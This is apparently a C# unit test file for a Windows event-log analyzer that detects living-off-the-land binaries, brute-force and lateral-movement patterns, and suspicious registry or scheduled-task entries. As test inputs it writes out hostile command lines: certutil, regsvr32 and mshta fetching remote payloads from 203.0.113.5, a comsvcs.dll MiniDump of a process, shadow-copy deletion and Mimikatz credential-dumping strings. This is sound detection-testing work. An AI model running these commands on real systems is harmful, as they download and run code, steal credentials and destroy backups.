using System;
using System.Collections.Generic;
using System.Linq;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>Wave 7, X2: the LOLBAS list and the correlation scenarios decide on named fields; an ordinary month gives nothing High or Critical.</summary>
    public class SessionEnginesFieldsTests
    {
        private const string Sys = @"C:\Windows\System32\";

        private static List<LolbasFinding> Lolbas(params ParsedEvent[] events) => new LolbasEngine().Analyze(events);

        private static string Shown(IEnumerable<LolbasFinding> f) => string.Join("\n", f.Select(x => $"{x.Severity} {x.BinaryName}: {x.CommandLine}"));

        [Fact]
        public void Ordinary_starts_of_the_listed_programs_are_not_findings()
        {
            var findings = Lolbas(
                Started(Sys + "msiexec.exe", @"C:\Windows\system32\msiexec.exe /V"),
                Started(Sys + "msiexec.exe", @"msiexec.exe /fa {90160000-008C-0000-1000-0000000FF1CE} /qn"),
                Started(@"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe", @"csc.exe /noconfig /fullpaths @""C:\Users\user\AppData\Local\Temp\abc\abc.cmdline""", Sys + @"WindowsPowerShell\v1.0\powershell.exe"),
                Started(Sys + "rundll32.exe", @"rundll32.exe shell32.dll,SHHelpShortcuts_RunDLL PrintersFolder"),
                SysmonStarted(Sys + "cscript.exe", @"cscript.exe C:\Windows\System32\slmgr.vbs /dli"),
                Started(Sys + "regsvr32.exe", @"regsvr32.exe /s scrobj.dll"),
                Started(Sys + "vssadmin.exe", "vssadmin.exe list shadows"),
                Started(Sys + "notepad.exe", @"notepad.exe ""C:\Users\user\Desktop\certutil -urlcache http rundll32.exe.txt"""),
                Started(@"C:\Program Files\Addin\helper.exe", "helper.exe /for winword.exe cmd.exe", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"),
                Started(Sys + "cmd.exe", "cmd.exe /c echo winword.exe"));
            Assert.True(findings.Count == 0, Shown(findings));
        }

        [Theory]
        [InlineData("certutil.exe", "certutil.exe -urlcache -split -f http://203.0.113.5/a.exe a.exe")]
        [InlineData("regsvr32.exe", "regsvr32.exe /s /n /u /i:http://203.0.113.5/a.sct scrobj.dll")]
        [InlineData("mshta.exe", "mshta.exe http://203.0.113.5/a.hta")]
        [InlineData("rundll32.exe", @"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Temp\x.dmp full")]
        [InlineData("vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")]
        public void The_attacks_are_found(string program, string line)
        {
            var finding = Assert.Single(Lolbas(Translated(Started(Sys + program, line))));
            Assert.True(finding.Severity is "High" or "Critical", finding.Severity);
            Assert.Equal(program, finding.BinaryName);
            Assert.Equal(line, finding.CommandLine);
            Assert.Equal("explorer.exe", finding.ParentProcess);
        }

        [Theory]
        [InlineData(@"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", @"WindowsPowerShell\v1.0\powershell.exe")]
        [InlineData(@"C:\Windows\System32\inetsrv\w3wp.exe", "cmd.exe")]
        public void A_console_under_an_office_program_or_a_web_server_is_found(string parent, string child)
        {
            var finding = Assert.Single(Lolbas(Translated(Started(Sys + child, child, parent))));
            Assert.Equal("High", finding.Severity);
        }

        // ---------------------------------------------------------------- correlation

        private static List<MultiEventCorrelationFinding> Correlate(params ParsedEvent[] events) => new SigmaCorrelationEngine().CorrelateEvents(events);

        private static ParsedEvent At(ParsedEvent e, int seconds)
        {
            e.TimeCreated = T0.AddSeconds(seconds);
            return e;
        }

        private static bool Serious(MultiEventCorrelationFinding f) => f.Severity is "High" or "Critical";

        private static IEnumerable<ParsedEvent> Failures(string user, string ip, int count, int from = 0, int logonType = 3) =>
            Enumerable.Range(from, count).Select(i => LogonFailed(user, ip, i, logonType: logonType));

        [Fact]
        public void A_password_series_followed_by_the_same_account_is_found()
        {
            var finding = Assert.Single(Correlate([.. Failures("ana", "192.0.2.7", 6), LoggedOn("ana", 3, "192.0.2.7", 7)]));
            Assert.Equal("High", finding.Severity);
            Assert.Contains("aceluiași cont", finding.AttackScenario);
            Assert.Equal(T0, finding.FirstEventUtc);
            Assert.Equal(T0.AddMinutes(7), finding.LastEventUtc);
            Assert.Equal(7, finding.InvolvedEventsCount);
        }

        [Fact]
        public void The_owner_who_remembers_the_password_at_the_keyboard_is_named_first_among_the_causes()
        {
            // one severity for every logon after a series (decision T11-8): the log does not show who sat at the keyboard, the text says that it can be the owner
            var finding = Assert.Single(Correlate([.. Failures("ana", "127.0.0.1", 6, logonType: 2), LoggedOn("ana", 2, "127.0.0.1", 7)]));
            Assert.Equal("High", finding.Severity);
            Assert.Contains("chiar pe această stație", finding.Description);
            Assert.Contains("la tastatură", finding.Description);
            Assert.Contains("Poate fi titularul, care și-a amintit parola", finding.Description);
            Assert.Contains("întrebați titularul contului", finding.ContainmentActionRo);
        }

        [Fact]
        public void Another_account_another_source_scattered_or_late_failures_are_not_a_series()
        {
            Assert.Empty(Correlate([.. Failures("ana", "192.0.2.7", 6), LoggedOn("ion", 3, "192.0.2.7", 7)]));
            Assert.Empty(Correlate([.. Failures("ana", "192.0.2.7", 6), LoggedOn("ana", 3, "192.0.2.8", 7)]));
            Assert.Empty(Correlate([.. Failures("ana", "192.0.2.7", 6), LoggedOn("ana", 3, "192.0.2.7", 40)]));
            Assert.Empty(Correlate([.. Failures("ana", "192.0.2.7", 6), LoggedOn("ana", 5, "192.0.2.7", 7)]));
            Assert.Empty(Correlate([.. Enumerable.Range(0, 6).Select(i => LogonFailed("ana", "192.0.2.7", i * 60)), LoggedOn("ana", 3, "192.0.2.7", 301)]));
        }

        [Fact]
        public void Shadow_copies_are_judged_by_the_command()
        {
            var deleted = Assert.Single(Correlate(Started(Sys + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")));
            Assert.Equal("Critical", deleted.Severity);
            var resized = Assert.Single(Correlate(Started(Sys + "vssadmin.exe", "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=401MB")));
            Assert.Equal("Medium", resized.Severity);
            Assert.Empty(Correlate(
                Started(Sys + "vssadmin.exe", "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=20GB"),
                Started(Sys + "cmd.exe", "cmd.exe /c echo delete shadows"),
                Script("# vssadmin delete shadows /all\r\nGet-Date")));
        }

        [Fact]
        public void A_psexec_like_service_after_a_network_logon_is_found()
        {
            var finding = Assert.Single(Correlate(LoggedOn("ana", 3, "192.0.2.7", 0), At(ServiceInstalled("PSEXESVC", @"%SystemRoot%\PSEXESVC.exe", start: "demand start"), 20)));
            Assert.Equal("High", finding.Severity);
            Assert.Equal(T0, finding.FirstEventUtc);
            Assert.Equal(T0.AddSeconds(20), finding.LastEventUtc);
        }

        [Fact]
        public void Management_tools_computer_accounts_and_later_logons_are_not_lateral_movement()
        {
            var sccm = ServiceInstalled("CcmExec", @"C:\Windows\CCM\CcmExec.exe", account: "LocalSystem");
            sccm.TimeCreated = T0.AddSeconds(30);
            Assert.Empty(Correlate(LoggedOn("svc.sccm", 3, "192.0.2.7"), sccm));
            var psexec = ServiceInstalled("PSEXESVC", @"%SystemRoot%\PSEXESVC.exe");
            psexec.TimeCreated = T0.AddSeconds(30);
            Assert.Empty(Correlate(LoggedOn("SRV$", 3, "192.0.2.7"), LoggedOn("ANONYMOUS LOGON", 3, "192.0.2.7"), psexec));
            Assert.Empty(Correlate(LoggedOn("ana", 3, "192.0.2.7", 1), psexec));
            Assert.Empty(Correlate(LoggedOn("ana", 3, "192.0.2.7", station: "ALT-PC"), psexec));
        }

        // ---------------------------------------------------------------- YARA over executed text; the case and the session

        [Fact]
        public void The_yara_count_looks_at_executed_text_only()
        {
            var (count, notEvaluated) = new LogAnalyzer.Infrastructure.AnalysisEngine().CountTextRuleMatches(
            [
                Started(Sys + "notepad.exe", @"notepad.exe C:\Kit\note.txt"),
                FileAccessed(@"D:\Kit\sekurlsa::logonpasswords.txt", "0x1"),
                Script("# sekurlsa::logonpasswords\r\nGet-Date"),
                ServiceInstalled("sekurlsa::logonpasswords", @"C:\Program Files\App\svc.exe"),
                Script("$x = 'sekurlsa::logonpasswords'; Invoke-Mimikatz -Command $x"),
            ]);
            Assert.Equal(1, count);
            Assert.Empty(notEvaluated);
        }

        [Fact]
        public void An_event_a_case_finding_tells_is_not_counted_again()
        {
            var told = Script("sekurlsa::logonpasswords");
            var other = At(Script("sekurlsa::logonpasswords"), 5);
            // the finding's copy of the event carries the summary of the case timeline, not the XML
            var finding = new DetectedIssue { RelatedEvents = [new ParsedEvent { EventId = 4104, MachineName = Host, TimeCreated = T0, Message = "rezumat" }] };
            Assert.Same(other, Assert.Single(CaseOverlap.NotInAFinding([told, other], [finding])));
        }

        // ---------------------------------------------------------------- imported tables and registry files

        private static async System.Threading.Tasks.Task<List<ParsedEvent>> Table(string name, string header, params string[] rows)
        {
            var dir = System.IO.Directory.CreateTempSubdirectory("x2triage").FullName;
            try
            {
                var file = System.IO.Path.Combine(dir, name);
                await System.IO.File.WriteAllLinesAsync(file, rows.Prepend(header));
                var list = new List<ParsedEvent>();
                await foreach (var e in new LogAnalyzer.Infrastructure.Parsers.TriageCsvParser().ParseArtifactAsync(file, default)) list.Add(e);
                return list;
            }
            finally { System.IO.Directory.Delete(dir, true); }
        }

        [Fact]
        public async System.Threading.Tasks.Task A_table_row_gets_its_level_from_the_rules_and_not_from_words()
        {
            var tasks = await Table("Audit_PC_ScheduledTasks.csv", "TaskName,TaskPath,State,Actions,RunAs", @"OneDrive Update,\,Ready,%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe,ana",
                @"Teams,\,Ready,C:\Users\user\AppData\Local\Microsoft\Teams\Update.exe --processStart Teams.exe,ana", @"Raport,\,Ready,powershell.exe -File C:\Scripts\raport.ps1,ana",
                @"rau,\,Ready,mshta.exe http://203.0.113.5/a.hta,ana");
            Assert.Equal(["Information", "Information", "Information", "High"], tasks.Select(e => e.Level));
            var history = await Table("Audit_PC_PowerShellHistory.csv", "User,Command", "ana,Invoke-Command -ComputerName SRV01 { Get-Date }", "ana,whoami", "ana,Get-ChildItem .\\downloads");
            Assert.All(history, e => Assert.Equal("Information", e.Level));
            var drivers = await Table("Audit_PC_KernelDrivers.csv", "Name,DisplayName,State,Path", @"disk,Disk,Running,C:\Windows\System32\drivers\disk.sys");
            Assert.Equal("Information", Assert.Single(drivers).Level);
            Assert.DoesNotContain("IsSigned", drivers[0].XmlData);
            Assert.Contains("nu este scris în fișier", drivers[0].Message);
        }

        [Fact]
        public async System.Threading.Tasks.Task A_local_user_is_not_an_administrator()
        {
            var user = Assert.Single(await Table("Audit_PC_LocalUsers.csv", "Name,Enabled,LastLogon", "ion,True,2026-11-01"));
            Assert.DoesNotContain("Administrator Local", user.Message);
            Assert.Contains("Rol de administrator: nu este scris în fișier", user.Message);
            Assert.Equal("Information", user.Level);
            var admin = Assert.Single(await Table("Audit_PC_LocalAdmins.csv", "Name,SID,PrincipalSource", @"LAB-PC\ana,S-1-5-21-1-2-3-1104,Local"));
            Assert.Contains("grupului administratorilor", admin.Message);
            var status = Assert.Single(await Table("Audit_PC_Defender.csv", "Setting,Value", "ComputerStatus,True"));
            Assert.DoesNotContain("Excludere", status.Message);
        }

        [Fact]
        public void A_run_value_from_AppData_is_ordinary_and_a_download_command_is_not()
        {
            var file = System.IO.Path.GetTempFileName();
            try
            {
                System.IO.File.WriteAllLines(file,
                [
                    "Windows Registry Editor Version 5.00", @"[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run]",
                    @"""OneDrive""=""\""C:\\Users\\user\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\"" /background""",
                    @"""Spotify""=""C:\\Users\\user\\AppData\\Roaming\\Spotify\\Spotify.exe""",
                    @"""x""=""mshta.exe http://203.0.113.5/a.hta""",
                    @"[HKEY_CURRENT_USER\Software\Temp]", @"""AppData""=""C:\\Temp""",
                ]);
#pragma warning disable CA1416
                var rows = new LogAnalyzer.Infrastructure.Parsers.OfflineRegistryParser().ParseRegFile(file).ToList();
#pragma warning restore CA1416
                Assert.Equal(["Info", "Info", "High", "Info"], rows.Select(r => r.SuspicionLevel));
            }
            finally { System.IO.File.Delete(file); }
        }

        [Fact]
        public void The_database_size_counts_the_wal_file()
        {
            var dir = System.IO.Directory.CreateTempSubdirectory("x2db").FullName;
            try
            {
                var db = System.IO.Path.Combine(dir, "a.db");
                System.IO.File.WriteAllBytes(db, new byte[1024 * 1024]);
                System.IO.File.WriteAllBytes(db + "-wal", new byte[2 * 1024 * 1024]);
                Assert.StartsWith("3", DatabaseFileSize.Text(db));
            }
            finally { System.IO.Directory.Delete(dir, true); }
        }

        [Fact]
        public void A_turn_of_the_live_queue_ends_when_its_time_is_spent_and_keeps_the_order()
        {
            var queue = new System.Collections.Concurrent.ConcurrentQueue<ParsedEvent>(Enumerable.Range(0, 2000).Select(i => new ParsedEvent { EventId = i }));
            var seen = new List<int>();
            var first = LogAnalyzer.Core.Services.Network.LiveBatching.Take(queue, 2000, TimeSpan.FromMilliseconds(20), e => { seen.Add(e.EventId); System.Threading.Thread.Sleep(2); });
            Assert.InRange(first.Count, 1, 100);
            var rest = LogAnalyzer.Core.Services.Network.LiveBatching.Take(queue, 2000, TimeSpan.FromMinutes(1), e => seen.Add(e.EventId));
            Assert.Equal(2000, first.Count + rest.Count);
            Assert.Equal(Enumerable.Range(0, 2000), seen);
        }

        [Fact]
        public void The_ordinary_command_lines_give_neither_list_anything_serious()
        {
            var events = OrdinaryCommands.All.SelectMany(c => new[]
            {
                Started(OrdinaryCommands.ImageOf(c.Line), c.Line, OrdinaryCommands.Full(c.Parent)), SysmonStarted(OrdinaryCommands.ImageOf(c.Line), c.Line, OrdinaryCommands.Full(c.Parent)),
            }).ToArray();
            var lolbas = Lolbas(events).Where(f => f.Severity is "High" or "Critical").ToList();
            Assert.True(lolbas.Count == 0, Shown(lolbas));
            Assert.DoesNotContain(Correlate(events), Serious);
        }

        /// <summary>The same event on a German Windows: only the XML field names stay.</summary>
        private static ParsedEvent Translated(ParsedEvent e)
        {
            e.Message = "Ein neuer Prozess wurde erstellt.";
            return e;
        }
    }
}
